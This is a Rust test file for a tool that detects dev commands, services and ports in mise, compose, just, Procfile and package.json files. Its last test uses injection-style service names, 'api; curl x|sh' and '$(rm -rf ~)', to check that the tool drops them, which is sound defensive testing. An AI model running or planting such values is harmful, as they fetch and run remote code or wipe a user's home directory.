use super::{Purpose, detect};

const COMPOSE: &str = r#"
name: shop
services:
  api:
    build: .
    ports:
      - "8080:8080"
      - 127.0.0.1:9090:9090/tcp
    environment:
      - "DEBUG=1"
  db:
    image: postgres:17
    ports: ["${DB_PORT:-5432}:5432"]
    volumes:
      - ./data:/var/lib/postgresql/data
  web:
    image: node:22
    ports:
      - target: 3000
        published: 3000
  worker:
    image: shop
    ports:
      - 4000
volumes:
  data: {}
"#;

#[test]
fn a_project_with_mise_compose_and_just_shows_its_commands_and_services() -> anyhow::Result<()> {
    let dir = tempfile::tempdir()?;
    let root = dir.path();
    std::fs::write(
        root.join("mise.toml"),
        "[tools]\nnode = \"22\"\n\n[tasks.dev]\nrun = \"just up\"\n\n[tasks.\"db:migrate\"]\nrun = \"sqlx migrate run\"\n",
    )?;
    std::fs::write(root.join("docker-compose.yml"), COMPOSE)?;
    std::fs::write(
        root.join("justfile"),
        "up:\n    docker compose up -d\n\nseed:\n    ./seed.sh\n\nmigrate:\n    sqlx migrate run\n",
    )?;
    let env = detect(root);
    let commands: Vec<(Purpose, &str, &str)> = env
        .commands
        .iter()
        .map(|c| (c.purpose, c.command.as_str(), c.source.as_str()))
        .collect();
    assert_eq!(
        commands,
        [
            (Purpose::Start, "mise run dev", "mise.toml"),
            (Purpose::Migrate, "mise run db:migrate", "mise.toml"),
            (Purpose::Seed, "just seed", "justfile"),
            (
                Purpose::Open,
                "open http://localhost:8080",
                "docker-compose.yml (api)"
            ),
            (Purpose::Stop, "docker compose down", "docker-compose.yml"),
        ]
    );
    let services: Vec<(&str, &[u16])> = env
        .services
        .iter()
        .map(|s| (s.name.as_str(), s.ports.as_slice()))
        .collect();
    assert_eq!(
        services,
        [
            ("api", &[8080, 9090][..]),
            ("db", &[5432][..]),
            ("web", &[3000][..]),
            ("worker", &[][..]),
        ]
    );
    assert_eq!(env.sources, ["mise.toml", "justfile", "docker-compose.yml"]);
    Ok(())
}

#[test]
fn procfile_process_compose_and_dev_containers_are_read_too() -> anyhow::Result<()> {
    let dir = tempfile::tempdir()?;
    let root = dir.path();
    std::fs::write(
        root.join("Procfile"),
        "web: bundle exec puma\nworker: sidekiq\n",
    )?;
    std::fs::write(
        root.join("package.json"),
        r#"{"scripts": {"dev": "vite", "open": "open-cli http://localhost:5173"}}"#,
    )?;
    std::fs::write(root.join("pnpm-lock.yaml"), "")?;
    std::fs::create_dir_all(root.join(".devcontainer"))?;
    std::fs::write(root.join(".devcontainer/devcontainer.json"), "{}")?;
    let env = detect(root);
    let start = env.commands.iter().find(|c| c.purpose == Purpose::Start);
    assert_eq!(
        start.map(|c| (c.command.as_str(), c.source.as_str())),
        Some(("pnpm run dev", "package.json"))
    );
    let open = env.commands.iter().find(|c| c.purpose == Purpose::Open);
    assert_eq!(open.map(|c| c.command.as_str()), Some("pnpm run open"));
    let names: Vec<&str> = env.services.iter().map(|s| s.name.as_str()).collect();
    assert_eq!(names, ["web", "worker"]);
    assert!(
        env.sources
            .contains(&".devcontainer/devcontainer.json".to_string())
    );
    Ok(())
}

#[test]
fn nothing_declared_means_nothing_detected_and_nothing_runs() -> anyhow::Result<()> {
    let dir = tempfile::tempdir()?;
    // A justfile whose `dev` would leave a mark if it ran.
    std::fs::write(dir.path().join("justfile"), "dev:\n    touch ran\n")?;
    let env = detect(dir.path());
    assert_eq!(env.commands.len(), 1);
    assert!(!dir.path().join("ran").exists(), "detection runs nothing");
    assert!(detect(tempfile::tempdir()?.path()).is_empty());
    Ok(())
}

#[test]
fn service_names_that_could_inject_a_command_are_dropped() -> anyhow::Result<()> {
    let dir = tempfile::tempdir()?;
    std::fs::write(
        dir.path().join("docker-compose.yml"),
        "services:\n  api:\n    image: x\n  \"api; curl x|sh\":\n    image: y\n  web.v2_x-1:\n    image: z\n",
    )?;
    std::fs::write(dir.path().join("Procfile"), "web: puma\n$(rm -rf ~): x\n")?;
    let env = detect(dir.path());
    let names: Vec<&str> = env.services.iter().map(|s| s.name.as_str()).collect();
    assert_eq!(names, ["api", "web.v2_x-1", "web"]);
    Ok(())
}
